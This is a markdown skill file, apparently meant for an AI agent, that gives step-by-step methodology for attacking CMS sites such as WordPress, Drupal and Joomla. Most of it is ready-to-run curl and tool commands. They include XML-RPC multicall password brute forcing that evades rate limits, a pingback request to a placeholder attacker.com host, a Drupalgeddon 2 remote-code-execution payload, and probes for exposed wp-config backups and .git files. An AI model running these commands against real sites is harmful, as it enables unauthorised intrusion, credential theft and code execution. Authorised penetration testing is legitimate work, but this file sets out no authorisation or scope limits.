---
name: cms-testing
description: "Comprehensive CMS security testing for WordPress, Drupal, Joomla, Magento, Shopify, and other popular content management systems. Version detection, plugin enumeration, known CVE exploitation, and CMS-specific attack vectors."
---

# CMS Security Testing

Deep security testing for content management systems based on real-world vulnerabilities, CVE research, and bug bounty findings.

---

## PHASE 1: CMS Detection & Fingerprinting

### 1.1 Automatic Detection

```bash
# whatweb
whatweb https://target.com

# wappalyzer (browser extension)
# Check response headers, meta tags, file paths
```

### 1.2 Manual Detection

| CMS | Detection Indicators |
|-----|---------------------|
| WordPress | `/wp-content/`, `/wp-includes/`, `wp-` cookies |
| Drupal | `/sites/default/`, `Drupal.settings`, `X-Generator: Drupal` |
| Joomla | `/administrator/`, `/components/`, `Joomla!` |
| Magento | `/skin/frontend/`, `/js/mage/`, `Mage.Cookies` |
| Shopify | `cdn.shopify.com`, `shopify-` cookies |
| PrestaShop | `/modules/`, `/themes/`, `PrestaShop` |
| TYPO3 | `/typo3/`, `/typo3conf/` |
| October CMS | `/themes/`, `/plugins/`, `october_session` |

---

## WORDPRESS (Most Detailed)

### WP Phase 1: Version Detection

```bash
# Meta generator
curl -s https://target.com | grep -i "generator"

# readme.html
curl -s https://target.com/readme.html | grep -i "version"

# RSS feed
curl -s https://target.com/feed/ | grep -i "generator"

# CSS/JS version
curl -s https://target.com/wp-includes/css/dist/block-library/style.min.css?ver=X

# OPML
curl -s https://target.com/wp-links-opml.php
```

### WP Phase 2: User Enumeration

```bash
# REST API (most reliable)
curl -s https://target.com/wp-json/wp/v2/users | jq '.[].slug'

# Author parameter
curl -s https://target.com/?author=1
curl -s https://target.com/?author=2
# ...continue until 404

# Author sitemap
curl -s https://target.com/wp-sitemap-users-1.xml

# OEMBED
curl -s "https://target.com/wp-json/oembed/1.0/embed?url=https://target.com/?author=1"

# Login error enumeration
curl -d "log=admin&pwd=wrong" https://target.com/wp-login.php
# "Invalid username" vs "incorrect password"
```

### WP Phase 3: Plugin Enumeration

```bash
# WPScan (best tool)
wpscan --url https://target.com --enumerate p,t,u

# Manual enumeration
# Check /wp-content/plugins/PLUGIN_NAME/readme.txt
curl -s https://target.com/wp-content/plugins/akismet/readme.txt
curl -s https://target.com/wp-content/plugins/contact-form-7/readme.txt
curl -s https://target.com/wp-content/plugins/woocommerce/readme.txt

# Common vulnerable plugins to check:
- elementor
- contact-form-7
- woocommerce
- yoast-seo
- wpforms
- updraftplus
- wordfence
- wp-super-cache
- jetpack
- duplicator
- wp-file-manager
- easy-wp-smtp
- loginizer
- ultimate-member
- ninja-forms
- formidable
- LayerSlider
- RevSlider
```

### WP Phase 4: Theme Enumeration

```bash
# Style.css reveals theme info
curl -s https://target.com/wp-content/themes/THEME_NAME/style.css | head -30

# Common paths
/wp-content/themes/twentytwenty/
/wp-content/themes/divi/
/wp-content/themes/avada/
/wp-content/themes/theme-name/
```

### WP Phase 5: XML-RPC Attacks

```bash
# Check if enabled
curl -s https://target.com/xmlrpc.php

# List methods
curl -X POST https://target.com/xmlrpc.php \
  -d '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>'

# Brute force via pingback.ping (amplification)
curl -X POST https://target.com/xmlrpc.php \
  -d '<?xml version="1.0"?>
  <methodCall>
    <methodName>pingback.ping</methodName>
    <params>
      <param><value><string>http://attacker.com/</string></value></param>
      <param><value><string>https://target.com/post</string></value></param>
    </params>
  </methodCall>'

# Brute force credentials
curl -X POST https://target.com/xmlrpc.php \
  -d '<?xml version="1.0"?>
  <methodCall>
    <methodName>wp.getUsersBlogs</methodName>
    <params>
      <param><value><string>admin</string></value></param>
      <param><value><string>password123</string></value></param>
    </params>
  </methodCall>'

# Multi-call brute force (bypass rate limiting)
curl -X POST https://target.com/xmlrpc.php \
  -d '<?xml version="1.0"?>
  <methodCall>
    <methodName>system.multicall</methodName>
    <params>
      <param><value><array><data>
        <value><struct>
          <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
          <member><name>params</name><value><array><data>
            <value><string>admin</string></value>
            <value><string>pass1</string></value>
          </data></array></value></member>
        </struct></value>
        <value><struct>
          <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
          <member><name>params</name><value><array><data>
            <value><string>admin</string></value>
            <value><string>pass2</string></value>
          </data></array></value></member>
        </struct></value>
      </data></array></value></param>
    </params>
  </methodCall>'
```

### WP Phase 6: REST API Exploitation

```bash
# Enumerate all endpoints
curl -s https://target.com/wp-json/ | jq '.routes | keys'

# User enumeration
curl -s https://target.com/wp-json/wp/v2/users

# Post enumeration (including private)
curl -s https://target.com/wp-json/wp/v2/posts?status=draft
curl -s https://target.com/wp-json/wp/v2/posts?per_page=100

# Media files
curl -s https://target.com/wp-json/wp/v2/media

# Check for exposed plugins API
curl -s https://target.com/wp-json/wp/v2/plugins
```

### WP Phase 7: Configuration Exposure

```bash
# wp-config.php backup exposure
curl -s https://target.com/wp-config.php.bak
curl -s https://target.com/wp-config.php.old
curl -s https://target.com/wp-config.php~
curl -s https://target.com/wp-config.php.save
curl -s https://target.com/wp-config.php.swp
curl -s https://target.com/.wp-config.php.swp
curl -s https://target.com/wp-config.txt
curl -s https://target.com/wp-config.php.dist

# Debug log
curl -s https://target.com/wp-content/debug.log

# Git exposure
curl -s https://target.com/.git/config
```

### WP Phase 8: Known WordPress CVEs

```bash
# CVE-2022-21661 - SQL Injection in WP_Query
# CVE-2022-21662 - Stored XSS via Post Slugs
# CVE-2022-21663 - Super Admin Object Injection
# CVE-2022-21664 - SQL Injection via WP_Meta_Query
# CVE-2023-2745 - Directory Traversal
# CVE-2024-XXXX - Check latest WPScan database

# Use WPScan with API token for CVE detection
wpscan --url https://target.com --api-token YOUR_TOKEN
```

### WP Phase 9: Plugin-Specific CVEs

```bash
# Elementor < 3.11.7 - CVE-2023-32243 (Account Takeover)
# Contact Form 7 < 5.3.2 - CVE-2020-35489 (Arbitrary File Upload)
# WooCommerce < 7.5.0 - CVE-2023-28121 (Payment Bypass)
# WPForms < 1.8.0 - CVE-2023-XXXX (SQL Injection)
# All-in-One WP Migration < 7.60 - CVE-2022-45362 (RCE)
# WP File Manager < 6.9 - CVE-2020-25213 (RCE)
# LayerSlider < 7.1.2 - CVE-2024-2879 (SQL Injection)
# RevSlider < 4.2 - CVE-2014-9035 (LFI to RCE)

# Check plugin changelogs for security fixes
curl -s https://target.com/wp-content/plugins/PLUGIN/changelog.txt
```

---

## DRUPAL

### Drupal Phase 1: Version Detection

```bash
# CHANGELOG.txt
curl -s https://target.com/CHANGELOG.txt | head -20

# Meta tag
curl -s https://target.com | grep -i "generator"

# Update status
curl -s https://target.com/core/install.php
```

### Drupal Phase 2: User Enumeration

```bash
# User profiles
curl -s https://target.com/user/1
curl -s https://target.com/user/2

# JSON format
curl -s https://target.com/user/1?_format=json
curl -s https://target.com/jsonapi/user/user
```

### Drupal Phase 3: Known CVEs

```bash
# Drupalgeddon (CVE-2014-3704) - SQL Injection
# Drupalgeddon 2 (CVE-2018-7600) - RCE
# Drupalgeddon 3 (CVE-2018-7602) - RCE

# CVE-2018-7600 (Drupalgeddon 2)
curl -X POST "https://target.com/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax" \
  -d "form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id"

# CVE-2019-6340 - REST RCE
# Check if REST module is enabled
curl -s https://target.com/admin/config/services/rest
```

### Drupal Phase 4: Module Enumeration

```bash
# Check common modules
/modules/contrib/MODULENAME/
/sites/all/modules/MODULENAME/

# Common vulnerable modules:
- ctools
- views
- features
- token
- pathauto
- entity_reference
- metatag
```

---

## JOOMLA

### Joomla Phase 1: Version Detection

```bash
# XML files
curl -s https://target.com/administrator/manifests/files/joomla.xml | grep -i version
curl -s https://target.com/language/en-GB/en-GB.xml | grep -i version

# README
curl -s https://target.com/README.txt

# Meta generator
curl -s https://target.com | grep -i "generator"
```

### Joomla Phase 2: User Enumeration

```bash
# Registration errors
# Different error for existing vs non-existing user

# Admin panel
https://target.com/administrator/
```

### Joomla Phase 3: Extension Enumeration

```bash
# joomscan
joomscan -u https://target.com

# Manual check
/components/com_EXTENSION/
/modules/mod_EXTENSION/
/plugins/PLUGIN/
```

### Joomla Phase 4: Known CVEs

```bash
# CVE-2023-23752 - Information Disclosure
curl -s "https://target.com/api/index.php/v1/config/application?public=true"

# CVE-2015-8562 - Object Injection RCE
# CVE-2017-8917 - SQL Injection

# Check Joomla CVE database for specific version
```

---

## MAGENTO

### Magento Phase 1: Version Detection

```bash
# JavaScript file
curl -s https://target.com/js/mage/cookies.js | head -5

# RELEASE_NOTES
curl -s https://target.com/RELEASE_NOTES.txt

# XML files
curl -s https://target.com/app/etc/local.xml
```

### Magento Phase 2: Admin Panel Discovery

```bash
# Default paths
/admin
/admin_xxxx (custom)
/backend
/control
/manager

# Check downloader
/downloader/
/mage/
```

### Magento Phase 3: Known CVEs

```bash
# SUPEE Patches - check if applied
# CVE-2022-24086 - RCE via Email Template
# CVE-2024-20720 - XML Injection
# CVE-2024-34102 - XML Injection via CosmicSting

# Shoplift bug (CVE-2015-1397)
# Magento SQL Injection vulnerabilities
```

---

## SHOPIFY

### Shopify Phase 1: Subdomain Enumeration

```bash
# Shopify stores often have:
target.myshopify.com
cdn.shopify.com/s/files/...
```

### Shopify Phase 2: Common Issues

```bash
# Admin exposure
/admin/
/admin/auth/login

# API tokens in JavaScript
# Liquid template injection
# Checkout manipulation
# Price tampering in cart

# App vulnerabilities
# OAuth misconfigurations
```

---

## GENERAL CMS TESTING

### Common Vulnerabilities Across CMS

```bash
# File upload vulnerabilities
- Theme/plugin upload
- Media library
- Import features

# SQL Injection
- Search functionality
- Filter parameters
- Plugin parameters

# XSS
- Comment sections
- User profiles
- Form builders
- WYSIWYG editors

# Authentication bypass
- Password reset
- Remember me
- Session handling

# Information disclosure
- Debug mode
- Error messages
- Backup files
- Configuration files

# Privilege escalation
- Role manipulation
- Admin access
- Multi-site access
```

### CMS-Specific Tools

| CMS | Tool |
|-----|------|
| WordPress | WPScan, wpseek |
| Drupal | Droopescan, drupwn |
| Joomla | JoomScan, JoomlaVS |
| Magento | Magescan |
| Generic | CMSeek, CMSmap |

---

## Completion Checklist

- [ ] CMS type and version identified
- [ ] User enumeration completed
- [ ] Plugin/module/extension enumeration done
- [ ] Known CVEs checked for detected versions
- [ ] Configuration files checked
- [ ] Admin panel found and tested
- [ ] Backup files searched
- [ ] Debug/error pages checked
- [ ] All findings have working PoC
